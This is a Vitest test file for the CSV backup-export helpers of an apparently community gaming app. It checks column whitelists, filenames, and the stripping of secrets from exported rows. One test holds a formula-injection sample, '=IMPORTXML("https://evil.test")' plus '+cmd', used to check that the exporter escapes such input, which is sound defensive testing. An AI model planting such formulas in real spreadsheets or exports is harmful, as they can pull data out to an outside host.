// Phase 11A — TDD for Backup Center pure helpers.
//
// These helpers are the SINGLE source of truth for:
//   - which columns each CSV backup contains (the privacy whitelist), and
//   - how a raw Convex doc is shaped into a safe export row.
//
// convex/backups.ts imports these directly (same pattern as
// attendance.ts → attendance-state), so the server can never leak a
// field that isn't in the whitelist.

import { describe, it, expect } from "vitest";
import {
  BACKUP_DATASETS,
  getBackupDataset,
  buildBackupFilename,
  pickColumns,
  shapeMemberDatabaseBackupRow,
  shapeSignedUserBackupRow,
  shapeProfileBackupRow,
  shapeRoomBackupRow,
  shapeParticipantBackupRow,
  shapeClaimBackupRow,
  shapeAuditLogBackupRow,
  summarizePushSubscriptions,
} from "./backup-export";
import { toCsv } from "./member-admin";

describe("BACKUP_DATASETS catalog", () => {
  it("has the 8 legacy + 3 consolidation datasets, each with columns + a filename slug", () => {
    const ids = BACKUP_DATASETS.map((d) => d.id);
    expect(ids).toEqual([
      "member_database",
      "signed_users",
      "profiles",
      "rooms",
      "participants",
      "claims",
      "audit_logs",
      "push_summary",
      "verified_member_profiles",
      "member_location_review",
      "account_profile_coverage",
    ]);
    for (const d of BACKUP_DATASETS) {
      expect(d.columns.length).toBeGreaterThan(0);
      expect(d.slug).toMatch(/^[a-z-]+$/);
      expect(d.label.length).toBeGreaterThan(0);
    }
  });

  it("getBackupDataset resolves by id and returns undefined for unknown", () => {
    expect(getBackupDataset("profiles")?.label).toBe("Profiles");
    expect(getBackupDataset("nope" as never)).toBeUndefined();
  });
});

describe("buildBackupFilename", () => {
  it("formats plp-backup-{slug}-YYYY-MM-DD.csv (UTC)", () => {
    const d = new Date(Date.UTC(2026, 5, 21, 10, 0, 0)); // 2026-06-21
    expect(buildBackupFilename("member_database", d)).toBe(
      "plp-backup-member-database-2026-06-21.csv",
    );
    expect(buildBackupFilename("push_summary", d)).toBe("plp-backup-push-summary-2026-06-21.csv");
    expect(buildBackupFilename("signed_users", d)).toBe("plp-backup-signed-users-2026-06-21.csv");
  });

  it("zero-pads month and day", () => {
    const d = new Date(Date.UTC(2026, 0, 5)); // 2026-01-05
    expect(buildBackupFilename("profiles", d)).toBe("plp-backup-profiles-2026-01-05.csv");
  });
});

describe("CSV export safety", () => {
  it("quotes all cells and prefixes formula-like user text", () => {
    const csv = toCsv(
      [
        {
          displayName: '=IMPORTXML("https://evil.test")',
          username: "+cmd",
          reviewText: "normal review",
        },
      ],
      ["displayName", "username", "reviewText"],
    );

    expect(csv).toBe(
      `"displayName","username","reviewText"\r\n"'=IMPORTXML(""https://evil.test"")","'+cmd","normal review"`,
    );
  });
});

describe("pickColumns (privacy whitelist primitive)", () => {
  it("keeps only whitelisted keys and drops everything else", () => {
    const out = pickColumns({ a: 1, b: 2, secret: "x" }, ["a", "b"]);
    expect(out).toEqual({ a: 1, b: 2 });
    expect("secret" in out).toBe(false);
  });

  it("represents missing fields as undefined (CSV renders empty)", () => {
    const out = pickColumns({ a: 1 }, ["a", "missing"]);
    expect(out.missing).toBeUndefined();
  });
});

describe("shapeMemberDatabaseBackupRow — excludes rawRow + searchText", () => {
  const raw = {
    _id: "row1",
    displayName: "Budi",
    email: "budi@mail.com",
    phone: "628123",
    status: "unclaimed",
    importId: "imp1",
    rowNumber: 3,
    duplicateKey: "email:budi@mail.com",
    rawRow: '{"A":"secret raw dump"}',
    normalizedSearchText: "budi searchable",
    note: "internal",
  };
  it("never includes rawRow or normalizedSearchText", () => {
    const shaped = shapeMemberDatabaseBackupRow(raw);
    expect("rawRow" in shaped).toBe(false);
    expect("normalizedSearchText" in shaped).toBe(false);
    expect(JSON.stringify(shaped)).not.toContain("secret raw dump");
  });
  it("keeps the admin-visible fields incl email/phone (admin-only export)", () => {
    const shaped = shapeMemberDatabaseBackupRow(raw);
    expect(shaped.displayName).toBe("Budi");
    expect(shaped.email).toBe("budi@mail.com");
    expect(shaped.status).toBe("unclaimed");
    expect(shaped.rowNumber).toBe(3);
  });
});

describe("shapeSignedUserBackupRow", () => {
  it("maps _id to signedUserId and excludes image/raw Clerk data", () => {
    const shaped = shapeSignedUserBackupRow({
      _id: "su1",
      clerkUserId: "user_1",
      displayName: "Pak Budi",
      username: "budi",
      email: "budi@example.com",
      profileStatus: "active",
      reviewConsent: true,
      reviewStatus: "approved",
      createdAt: 1,
      updatedAt: 2,
      lastSeenAt: 3,
      appLastOpenedAt: 4,
      imageUrl: "https://img.example/avatar.png",
      rawClerkUser: { secret: true },
    });
    expect(shaped.signedUserId).toBe("su1");
    expect(shaped.clerkUserId).toBe("user_1");
    expect(shaped.email).toBe("budi@example.com");
    expect("imageUrl" in shaped).toBe(false);
    expect("rawClerkUser" in shaped).toBe(false);
  });
});

describe("shapeProfileBackupRow", () => {
  it("maps _id → profileId and keeps profile fields", () => {
    const shaped = shapeProfileBackupRow({
      _id: "prof1",
      clerkUserId: "user_1",
      whatsappName: "Pak Budi",
      ingameNickname: "BudiGG",
      mobileLegendId: "123",
      mainRole: "Roam",
      currentRank: "Mythic",
      createdAt: 1,
      updatedAt: 2,
      avatar: "should-not-matter",
    });
    expect(shaped.profileId).toBe("prof1");
    expect(shaped.clerkUserId).toBe("user_1");
    expect(shaped.ingameNickname).toBe("BudiGG");
  });

  it("exports canonical MLBB fields and falls back for legacy rows", () => {
    const shaped = shapeProfileBackupRow({
      _id: "prof2",
      mobileLegendId: "579604835",
      mlbbServer: "8310",
    });

    expect(shaped.mlbbId).toBe("579604835");
    expect(shaped.mlbbServerId).toBe("8310");
  });
});

describe("shapeRoomBackupRow — counts passed in, no storage ids", () => {
  it("maps _id → roomId, includes counts, excludes storage ids", () => {
    const shaped = shapeRoomBackupRow(
      {
        _id: "room1",
        roomCode: "MABAR1",
        title: "Mabar Jumat",
        status: "Open",
        matchTime: "20:00",
        createdAt: 1,
        updatedAt: 2,
        ogImageStorageId: "stor_secret",
      },
      { participantCount: 12, teamCount: 2 },
    );
    expect(shaped.roomId).toBe("room1");
    expect(shaped.roomCode).toBe("MABAR1");
    expect(shaped.participantCount).toBe(12);
    expect(shaped.teamCount).toBe(2);
    expect("ogImageStorageId" in shaped).toBe(false);
  });
});

describe("shapeParticipantBackupRow", () => {
  it("maps _id → participantId and keeps roster fields", () => {
    const shaped = shapeParticipantBackupRow({
      _id: "p1",
      name: "Budi",
      nickname: "BudiGG",
      mainRole: "Roam",
      assignedRole: "Jungle",
      rank: "Mythic",
      teamName: "Team A",
      status: "valid",
      roomCode: "MABAR1",
      clerkUserId: "user_1",
    });
    expect(shaped.participantId).toBe("p1");
    expect(shaped.name).toBe("Budi");
    expect(shaped.teamName).toBe("Team A");
  });
});

describe("shapeClaimBackupRow", () => {
  it("maps _id → claimId and keeps claim audit fields", () => {
    const shaped = shapeClaimBackupRow({
      _id: "c1",
      memberDatabaseRowId: "row1",
      clerkUserId: "user_1",
      status: "pending",
      matchReason: "email",
      requestedAt: 10,
    });
    expect(shaped.claimId).toBe("c1");
    expect(shaped.status).toBe("pending");
    expect(shaped.matchReason).toBe("email");
  });
});

describe("shapeAuditLogBackupRow — excludes before/after JSON", () => {
  it("never includes before or after dumps", () => {
    const shaped = shapeAuditLogBackupRow({
      _id: "a1",
      action: "row_updated",
      actorLabel: "admin",
      createdAt: 5,
      before: '{"huge":"dump"}',
      after: '{"huge":"dump2"}',
      metadata: '{"mode":"all"}',
    });
    expect("before" in shaped).toBe(false);
    expect("after" in shaped).toBe(false);
    expect(shaped.auditId).toBe("a1");
    expect(shaped.action).toBe("row_updated");
    expect(shaped.metadata).toBe('{"mode":"all"}');
  });
});

describe("summarizePushSubscriptions — aggregates by clerkUserId, NO secrets", () => {
  const subs = [
    {
      clerkUserId: "user_1",
      isActive: true,
      lastSeenAt: 100,
      createdAt: 10,
      updatedAt: 50,
      endpoint: "https://push.example/secret-endpoint",
      p256dh: "secretkey",
      auth: "secretauth",
    },
    {
      clerkUserId: "user_1",
      isActive: false,
      lastSeenAt: 200,
      createdAt: 5,
      updatedAt: 80,
      endpoint: "https://push.example/another",
      p256dh: "k2",
      auth: "a2",
    },
    { clerkUserId: "user_2", isActive: true, lastSeenAt: 70, createdAt: 7, updatedAt: 70 },
  ];

  it("groups per user with active/inactive counts and max lastSeenAt", () => {
    const rows = summarizePushSubscriptions(subs);
    const u1 = rows.find((r) => r.clerkUserId === "user_1")!;
    expect(u1.activeSubscriptionCount).toBe(1);
    expect(u1.inactiveSubscriptionCount).toBe(1);
    expect(u1.lastSeenAt).toBe(200);
    expect(u1.createdAt).toBe(5); // earliest
    expect(u1.updatedAt).toBe(80); // latest
    expect(rows.find((r) => r.clerkUserId === "user_2")!.activeSubscriptionCount).toBe(1);
  });

  it("never leaks endpoint / p256dh / auth", () => {
    const rows = summarizePushSubscriptions(subs);
    const blob = JSON.stringify(rows);
    expect(blob).not.toContain("secret-endpoint");
    expect(blob).not.toContain("secretkey");
    expect(blob).not.toContain("secretauth");
    for (const r of rows) {
      expect("endpoint" in r).toBe(false);
      expect("p256dh" in r).toBe(false);
      expect("auth" in r).toBe(false);
    }
  });

  it("treats missing isActive as active (subscriptions default to active)", () => {
    const rows = summarizePushSubscriptions([{ clerkUserId: "u", lastSeenAt: 1 }]);
    expect(rows[0].activeSubscriptionCount).toBe(1);
    expect(rows[0].inactiveSubscriptionCount).toBe(0);
  });
});
